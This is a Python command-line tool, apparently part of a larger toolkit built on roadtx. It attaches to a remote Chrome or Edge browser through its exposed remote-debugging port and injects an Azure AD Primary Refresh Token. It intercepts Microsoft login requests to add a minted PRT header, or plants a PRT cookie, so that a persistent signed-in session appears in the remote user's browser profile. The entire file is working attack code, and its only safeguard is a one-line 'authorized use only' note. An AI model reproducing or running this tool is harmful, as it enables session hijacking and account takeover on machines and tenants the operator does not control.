#!/usr/bin/env python3
"""
remote_inject.py — inject an Azure AD PRT session into a REMOTE Chrome/Edge that
is already running with remote debugging enabled (--remote-debugging-port), over
the LAN. No software is installed on the target machine — you only need the CDP
port to be reachable (see README for the prerequisites on the target side).

This is the remote counterpart of cdp_inject.py:
  * cdp_inject.py    launches Chrome locally, then injects.
  * remote_inject.py attaches to an already-running remote Chrome (found with
    scan_cdp.py) and injects into one of its page targets.

Both share the exact same injection mechanism (cdp_common.py):
  * Mode "header" (default, recommended): CDP Fetch domain adds a freshly
    minted PRT cookie (KDF v2, x-ms-RefreshTokenCredential header, Edge user
    agent) to every login.microsoftonline.com authorize/login/kmsi/reprocess/
    resume request, then the helper navigates a tab to --target-url. Azure AD
    validates the PRT and plants ESTSAUTH/ESTSAUTHPERSISTENT cookies into the
    browser profile — the persistent session.
  * Mode "cookie" (fallback/experimental): one PRT cookie planted via
    Network.setCookie, valid ~5 minutes.

Remote etiquette: the remote browser is NOT ours, so we never call
Browser.close. By default we only close a tab we ourselves created via
/json/new; tabs that already existed are left alone. --keep-open keeps even
our own tab open.

Requires: Python 3.9+, websocket-client, roadlib (pip install roadtx
websocket-client). The HTTP probing parts are stdlib-only.

Exit codes:
  0  success (session present / injected)
  1  error
  2  usage error
  3  --check-only: remote profile exists but NOT signed in

Authorized use only — only inject into machines you own/operate.
"""

import argparse
import sys
import time

from cdp_common import (CDP, Logger, cdp_version, get_all_cookies, has_estsauth,
                        is_cdp_version, load_prt, make_header_interceptor,
                        pick_page_target, plant_prt_cookie, rewrite_ws_url,
                        HAS_ROADLIB, websocket)


def parse_target(spec):
    """'host:port' or 'host' -> (host, port). Port defaults to 9222."""
    if ":" in spec:
        host, port = spec.rsplit(":", 1)
        if port.isdigit():
            return host, int(port)
    return spec, 9222


def close_own_tab(cdp, target_id):
    """Best-effort close of a tab we created. The ws may die with the tab."""
    try:
        cdp.call("Target.closeTarget", {"targetId": target_id}, timeout=5)
    except Exception:
        pass


def run(args, logger):
    host, port = parse_target(args.target)
    logger.log(f"Probing CDP endpoint {host}:{port} …")
    try:
        ver = cdp_version(host, port, timeout=3.0)
    except Exception as exc:
        raise RuntimeError(
            f"no CDP endpoint at {host}:{port} ({exc}). Is Chrome/Edge running "
            f"there with --remote-debugging-port={port} and is the port "
            f"reachable? (run scan_cdp.py --check-host {host})")
    if not is_cdp_version(ver):
        raise RuntimeError(
            f"{host}:{port} answered but is not a Chrome DevTools endpoint — "
            "refusing to inject into an unknown service.")

    logger.log(f"Remote browser: {ver.get('Browser')} "
               f"(protocol {ver.get('Protocol-Version')})")

    if not args.check_only:
        prt, session_key = load_prt(args.prt_file, args.prt_json)
        if args.prt_json is not None:
            logger.log("PRT source: --prt-json (imported from phone)")
        elif args.prt_file == "-":
            logger.log("PRT source: stdin (imported from phone)")
        else:
            logger.log(f"PRT file: {args.prt_file}")
    else:
        logger.log("check-only mode: no PRT needed")

    target_id, ws_url, created_tab = pick_page_target(host, port, create=True, timeout=3.0)
    ws_url = rewrite_ws_url(ws_url, host, port)
    logger.log(f"Attached to page target {target_id[:8]}… ({ws_url})")
    if created_tab:
        logger.log("  (no open page found — opened a fresh about:blank tab)")

    cdp = CDP(ws_url, logger)
    try:
        # --- idempotency check: already signed in? ---
        cdp.call("Network.enable")
        cookies = get_all_cookies(cdp)
        signed_in = has_estsauth(cookies)
        if args.check_only:
            logger.log("check-only: remote profile " +
                       ("ALREADY signed in" if signed_in else "NOT signed in"))
            if created_tab and not args.keep_open:
                close_own_tab(cdp, target_id)
            return 0 if signed_in else 3
        if signed_in and not args.force:
            logger.log("Remote Chrome profile already has an Azure AD session "
                       "(ESTSAUTH cookie present) — skipping injection. "
                       "Use --force to re-inject.")
            if created_tab and not args.keep_open:
                close_own_tab(cdp, target_id)
            return 0

        if args.mode == "cookie":
            plant_prt_cookie(cdp, prt, session_key, logger)
        else:
            cdp.call("Fetch.enable", {
                "patterns": [{"urlPattern": "*login.microsoftonline.com/*",
                              "requestStage": "Request"}]
            })
            cdp.request_handler = make_header_interceptor(cdp, prt, session_key, logger)

        logger.log(f"Navigating tab to {args.target_url} …")
        cdp.call("Page.enable")
        cdp.send("Page.navigate", {"url": args.target_url})  # fire-and-forget

        # Wait for the sign-in to complete (ESTSAUTH cookies appear in profile)
        deadline = time.time() + args.timeout
        last_check = 0.0
        success = False
        while time.time() < deadline:
            cdp.drain(2)
            if time.time() - last_check >= 2:
                last_check = time.time()
                try:
                    cookies = get_all_cookies(cdp)
                except Exception as exc:
                    logger.log(f"WARNING: CDP connection lost while waiting: {exc}")
                    success = False
                    break
                if has_estsauth(cookies):
                    success = True
                    break
        if success:
            logger.log("SUCCESS: Azure AD session established in the remote Chrome profile.")
        else:
            logger.log(f"WARNING: no ESTSAUTH cookie detected within {args.timeout}s. "
                       "The remote browser may be waiting for interactive MFA — "
                       "complete the sign-in in the tab, or re-run with --keep-open.")

        if created_tab and not args.keep_open:
            close_own_tab(cdp, target_id)
        return 0 if success else 1
    finally:
        cdp.close()


def parse_args(argv):
    p = argparse.ArgumentParser(description=__doc__,
                                formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--prt-file", default="roadtx.prt",
                   help="roadtx PRT file (default: roadtx.prt). Pass '-' to read "
                        "the PRT JSON from stdin. Not needed with --check-only.")
    p.add_argument("--prt-json", default=None,
                   help="roadtx.prt content as an inline JSON string (e.g. pasted "
                        "from the phone's clipboard after 'Copy JSON'). Takes "
                        "precedence over --prt-file.")
    p.add_argument("--target", required=True, metavar="HOST:PORT",
                   help="CDP endpoint found by scan_cdp.py, e.g. 192.168.1.50:9222 "
                        "(port defaults to 9222 if omitted)")
    p.add_argument("--target-url", default="https://myapps.microsoft.com",
                   help="URL to open in the remote tab after injection "
                        "(default: My Apps portal)")
    p.add_argument("--timeout", type=int, default=240,
                   help="Seconds to wait for sign-in to complete (default 240)")
    p.add_argument("--mode", choices=["header", "cookie"], default="header",
                   help="header = inject x-ms-RefreshTokenCredential on each auth "
                        "request (recommended); cookie = plant one PRT cookie via "
                        "Network.setCookie (experimental fallback)")
    p.add_argument("--keep-open", action="store_true",
                   help="Leave the tab open after injection (default: close only "
                        "tabs we created; existing tabs are never closed)")
    p.add_argument("--force", action="store_true",
                   help="Re-inject even if the remote profile already has an "
                        "ESTSAUTH session")
    p.add_argument("--check-only", action="store_true",
                   help="Only check whether the remote profile is signed in; "
                        "exit 0 if yes, 3 if no. No PRT needed.")
    p.add_argument("--log-file", default=None, help="Append log output to this file")
    return p.parse_args(argv)


def main(argv=None):
    args = parse_args(argv)
    logger = Logger(args.log_file)
    if websocket is None:
        logger.log("ERROR: 'websocket-client' module missing (pip install websocket-client)")
        return 2
    if not args.check_only and not HAS_ROADLIB:
        logger.log("ERROR: roadlib missing — install roadtx (pip install roadtx)")
        return 2
    try:
        return run(args, logger)
    except FileNotFoundError as exc:
        logger.log(f"ERROR: {exc}")
        return 1
    except TimeoutError as exc:
        logger.log(f"ERROR: {exc}")
        return 1
    except ValueError as exc:
        logger.log(f"ERROR: {exc}")
        return 1
    except RuntimeError as exc:
        logger.log(f"ERROR: {exc}")
        return 1
    except Exception as exc:
        logger.log(f"ERROR: {type(exc).__name__}: {exc}")
        return 1


if __name__ == "__main__":
    sys.exit(main())
